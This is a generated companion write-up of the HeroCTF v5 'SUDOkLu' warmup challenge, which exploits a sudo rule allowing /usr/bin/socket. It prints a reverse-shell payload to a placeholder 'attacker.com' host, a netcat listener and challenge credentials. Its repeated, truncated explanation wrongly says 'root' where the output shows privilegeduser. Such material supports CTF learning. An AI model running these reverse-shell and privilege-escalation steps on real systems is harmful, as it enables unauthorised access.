# SUDOkLu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9B8F990865962A1A`
> Repository: HeroCTF/HeroCTF_v5
> Original path: System/SUDOkLu/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/System/SUDOkLu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

This is a warmup to get you going. Your task is to read /home/privilegeduser/flag.txt. For our new commers, the title might steer you in the right direction ;). Good luck! Credentials: user:password123 Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Concept

This is a warmup to get you going. Your task is to read /home/privilegeduser/flag.txt. For our new commers, the title might steer you in the right direction ;). Good luck! Credentials: user:password123 Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for SUDOkLu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Tools

netcat

## Phases

### analysis: Write up

In this challenge you have to exploit a very common misconfiguration on linux systems. The -l option allows you to check yout user's privileges. Here you can see that he can run /usr/bin/socket as root. https://gtfobins.github.io/ is a great ressource everytime you encouter this case scenario. Just go to the page about the socket command, and you will find the following payload: In our case, let's build a local reverse shell: Terminal 1: Terminal 2: You should get a shell as privilegeduser in Te

Documented artifact:
$ sudo -l
Matching Defaults entries for user on 5e21499cd6f4:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User user may run the following commands on 5e21499cd6f4:
    (privilegeduser) NOPASSWD: /usr/bin/socket

**Expected:** Connection received on 127.0.0.1 38344
$ id
uid=1001(privilegeduser) gid=1001(privilegeduser) groups=1001(privilegeduser)
$ cat /home/privilegeduser/flag.txt
<REDACTED_FLAG>

### analysis: Write up (command 2)

In this challenge you have to exploit a very common misconfiguration on linux systems. The -l option allows you to check yout user's privileges. Here you can see that he can run /usr/bin/socket as root. https://gtfobins.github.io/ is a great ressource everytime you encouter this case scenario. Just go to the page about the socket command, and you will find the following payload: In our case, let's build a local reverse shell: Terminal 1: Terminal 2: You should get a shell as privilegeduser in Te

Documented artifact:
RHOST=attacker.com
RPORT=12345
socket -qvp '/bin/sh -i' $RHOST $RPORT

**Expected:** Connection received on 127.0.0.1 38344
$ id
uid=1001(privilegeduser) gid=1001(privilegeduser) groups=1001(privilegeduser)
$ cat /home/privilegeduser/flag.txt
<REDACTED_FLAG>

### analysis: Write up (command 3)

In this challenge you have to exploit a very common misconfiguration on linux systems. The -l option allows you to check yout user's privileges. Here you can see that he can run /usr/bin/socket as root. https://gtfobins.github.io/ is a great ressource everytime you encouter this case scenario. Just go to the page about the socket command, and you will find the following payload: In our case, let's build a local reverse shell: Terminal 1: Terminal 2: You should get a shell as privilegeduser in Te

```bash
nc -nlvp 8888
```

**Expected:** Connection received on 127.0.0.1 38344
$ id
uid=1001(privilegeduser) gid=1001(privilegeduser) groups=1001(privilegeduser)
$ cat /home/privilegeduser/flag.txt
<REDACTED_FLAG>

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `System/SUDOkLu/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/System/SUDOkLu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
